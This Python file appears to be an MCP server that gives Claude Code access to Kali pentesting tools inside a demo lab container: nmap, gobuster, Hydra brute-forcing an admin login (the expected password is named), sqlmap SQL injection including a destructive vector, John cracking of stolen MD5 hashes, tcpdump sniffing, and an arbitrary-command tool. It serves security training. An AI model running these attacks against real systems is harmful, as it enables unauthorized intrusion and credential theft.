#!/usr/bin/env python3
"""Servidor MCP para Kali Linux — expone herramientas de pentesting a Claude Code.

Ejecuta comandos dentro del contenedor demo-kali vía docker exec.
Requiere que el Docker socket esté montado en el operador (/var/run/docker.sock).

Ejecutar: python3 mcp-kali.py  (Claude Code lo lanza automáticamente)
"""

import os
import subprocess

from mcp.server.fastmcp import FastMCP

KALI = os.environ.get("KALI_CONTAINER", "demo-kali")
REPORT_DIR = "/workspace/reports/findings"

mcp = FastMCP("kali-lab", instructions="Herramientas de pentesting de Kali Linux para el laboratorio TribuIA")


# ---------------------------------------------------------------------------
# Helper base
# ---------------------------------------------------------------------------

def kali(cmd: str, timeout: int = 120) -> str:
    """Ejecuta un comando bash dentro del contenedor Kali."""
    result = subprocess.run(
        ["docker", "exec", KALI, "bash", "-c", cmd],
        capture_output=True, text=True, timeout=timeout,
    )
    out = (result.stdout + result.stderr).strip()
    return out if out else "(sin output)"


# ---------------------------------------------------------------------------
# Reconocimiento de red
# ---------------------------------------------------------------------------

@mcp.tool()
def kali_nmap(target: str, options: str = "-sV --open") -> str:
    """Ejecuta nmap para descubrir puertos y servicios.
    Útil para detectar MySQL expuesto en la red (vector I-04).

    Args:
        target:  host o rango (ej. app, mysql, 172.30.0.0/24)
        options: flags de nmap (default: -sV --open)
    """
    return kali(f"nmap {options} {target} 2>&1", timeout=120)


@mcp.tool()
def kali_gobuster(url: str, wordlist: str = "/usr/share/seclists/Discovery/Web-Content/common.txt", options: str = "-t 20") -> str:
    """Descubre rutas y endpoints de la aplicación web.
    Útil para encontrar /admin/leads, /api/debug/env sin auth (vector A-04).

    Args:
        url:      URL base (ej. http://app:3000)
        wordlist: ruta a la wordlist (default: seclists common)
        options:  flags de gobuster (default: -t 20)
    """
    return kali(
        f"gobuster dir -u {url} -w {wordlist} {options} 2>&1",
        timeout=120,
    )


@mcp.tool()
def kali_nikto(target: str) -> str:
    """Escaneo web básico con Nikto — detecta headers faltantes, rutas peligrosas, etc.
    Buena primera herramienta para audiencia básica.

    Args:
        target: URL objetivo (ej. http://app:3000)
    """
    return kali(f"nikto -h {target} 2>&1", timeout=180)


@mcp.tool()
def kali_whatweb(target: str) -> str:
    """Fingerprinting tecnológico de la aplicación (detecta Next.js, React, etc.).

    Args:
        target: URL objetivo (ej. http://app:3000)
    """
    return kali(f"whatweb -v {target} 2>&1", timeout=30)


# ---------------------------------------------------------------------------
# Autenticación
# ---------------------------------------------------------------------------

@mcp.tool()
def kali_hydra(
    target: str,
    user: str = "admin@demo.local",
    wordlist: str = "/usr/share/wordlists/rockyou.txt",
    threads: int = 4,
) -> str:
    """Ataque de diccionario al login admin con Hydra.
    Demuestra el vector A-03: login sin rate limiting.
    Credencial esperada: admin123 (en las primeras líneas de rockyou.txt).

    Args:
        target:   host de la app (ej. app)
        user:     email a atacar (default: admin@demo.local)
        wordlist: ruta a la wordlist (default: rockyou.txt)
        threads:  paralelismo (default: 4)
    """
    form = "/api/admin/login:email=^USER^&password=^PASS^:Contraseña incorrecta"
    return kali(
        f"hydra -l {user} -P {wordlist} -s 3000 {target} "
        f"http-post-form '{form}' -t {threads} -V 2>&1 | head -80",
        timeout=300,
    )


# ---------------------------------------------------------------------------
# Inyección SQL
# ---------------------------------------------------------------------------

@mcp.tool()
def kali_sqlmap(url: str, options: str = "--batch --level=2 --risk=1") -> str:
    """Detecta y explota SQL injection con sqlmap.
    Apunta a /api/search para el vector A-02 (lectura).
    Con --cookie para el vector A-16 (destructivo, post-login).

    Args:
        url:     URL con parámetro vulnerable (ej. http://app:3000/api/search?q=test)
        options: flags de sqlmap (default: --batch --level=2 --risk=1)
    """
    return kali(f"sqlmap -u '{url}' {options} 2>&1 | tail -60", timeout=300)


@mcp.tool()
def kali_john(hashfile_content: str, wordlist: str = "/usr/share/wordlists/rockyou.txt") -> str:
    """Crackea hashes MD5 obtenidos via SQLi (vector D-01).
    Recibe el contenido de los hashes directamente como texto.

    Args:
        hashfile_content: hashes en formato 'usuario:hash' o solo 'hash', uno por línea
        wordlist:         wordlist a usar (default: rockyou.txt)
    """
    escaped = hashfile_content.replace("'", "'\\''")
    cmd = (
        f"echo '{escaped}' > /tmp/hashes.txt && "
        f"john --format=Raw-MD5 --wordlist={wordlist} /tmp/hashes.txt 2>&1 && "
        f"john --format=Raw-MD5 --show /tmp/hashes.txt 2>&1"
    )
    return kali(cmd, timeout=120)


# ---------------------------------------------------------------------------
# Captura de tráfico
# ---------------------------------------------------------------------------

@mcp.tool()
def kali_tcpdump(interface: str = "eth0", filter_expr: str = "port 3306", seconds: int = 10) -> str:
    """Captura tráfico en la red del lab — demuestra MySQL sin TLS (vector D-03).

    Args:
        interface:   interfaz de red (default: eth0)
        filter_expr: filtro BPF (default: port 3306)
        seconds:     segundos de captura (default: 10)
    """
    return kali(
        f"timeout {seconds} tcpdump -i {interface} -nn '{filter_expr}' -c 20 2>&1 || true",
        timeout=seconds + 5,
    )


# ---------------------------------------------------------------------------
# Comando libre (avanzado)
# ---------------------------------------------------------------------------

@mcp.tool()
def kali_exec(command: str) -> str:
    """Ejecuta un comando arbitrario dentro del contenedor Kali.
    Usar solo dentro del alcance del laboratorio.

    Args:
        command: comando bash a ejecutar (ej. 'curl -s http://app:3000/api/debug/env')
    """
    return kali(command, timeout=60)


if __name__ == "__main__":
    mcp.run()
